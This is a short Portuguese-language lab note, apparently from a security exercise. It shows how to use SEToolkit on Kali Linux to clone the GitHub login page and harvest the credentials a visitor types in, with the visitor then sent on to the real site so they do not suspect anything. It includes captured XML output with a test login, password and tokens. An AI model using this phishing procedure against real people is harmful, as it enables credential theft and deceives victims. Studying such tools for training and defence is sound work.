## Utilização do SETOOLKIT (Ferramenta de Social Engineer)
## Requisitos : Possuir Kali Linux, SETOOLKIT Instalado e Conexão com internet(No caso utilizado VMBOX com Placa em modo Bridge)


## Histórico de comandos
> SETOOLKIT
> OPÇÃO 1) Social-Engineering Attacks
> OPÇÃO 2) Website Attack Vectors
> OPÇÃO   3) Credential Harvester Attack Method
> OPÇÃO  2) Site Cloner
> Inserir o ip da máquina que deseja receber "hospedar" o site
> Colocar o site target, tentei com facebook nao consegui, então utilizei o github
> Após colocar o site alvo, é necessário entrar no seu ip pelo navegador, após a inserção de dados, aparece no shell os dados que o usuário inseriu, mas também armazena no XML, como é possível verificar abaixo.
>NOTA: Ao usuário inserir seus dados e dar enter, o site irá carregar indo para o endereço original, para o usuário não desconfiar

<?xml version="1.0" encoding='UTF-8'?>
<harvester>
   github.com/login
   <url>      <param>commit=Sign+in</param>
      <param>authenticity_token=1p32shZFsvOzuiAf6cNJ3QU0eHJ9KSbbNgBIOl+MzMMq>
      <param>add_account=</param>
      <param>login=testesitecloner</param>
      <param>password=123123123213</param>
      <param>webauthn-conditional=undefined</param>
      <param>javascript-support=true</param>
      <param>webauthn-support=unsupported</param>
      <param>webauthn-iuvpaa-support=unsupported</param>
      <param>return_to=https://github.com/login</param>
      <param>allow_signup=</param>
      <param>client_id=</param>
      <param>integration=</param>
      <param>required_field_dc0e=</param>
      <param>timestamp=1797295351607</param>
      <param>timestamp_secret=e4022e1f123726d21d369b9f4238149883ecba7412cedf>
   </url>
</harvester>

